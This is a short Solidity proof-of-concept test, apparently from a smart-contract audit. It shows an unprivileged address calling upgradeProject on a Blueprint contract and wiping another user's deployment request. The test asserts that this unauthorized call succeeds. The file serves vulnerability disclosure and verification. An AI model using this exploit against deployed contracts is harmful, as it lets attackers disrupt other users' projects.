// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_421_L06_r1 is ExhibitHarness {
    address internal constant ALICE = address(0xA11CE1);
    address internal constant BOB = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(ALICE);
        _attacker(BOB);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980));
        string memory proposal = "base64ProposalData";
        string memory url = "https://app.crestal.network";

        // Alice legitimately creates a project and a deployment request for it.
        vm.prank(ALICE);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
        require(reqId != bytes32(0), "setup: deployment request failed");
        require(blueprint.getLatestUserProjectID(ALICE) == pid, "setup: project not owned by Alice");

        // Bob, an unprivileged attacker, nullifies Alice's project deployment request id.
        bytes memory data = abi.encodeCall(BlueprintCore.upgradeProject, (pid));
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: unprivileged upgradeProject did not succeed");

        // The project still exists and belongs to Alice, yet its request state was wiped by Bob.
        assertEq(blueprint.getLatestUserProjectID(ALICE), pid, "project should still exist");
    }
}
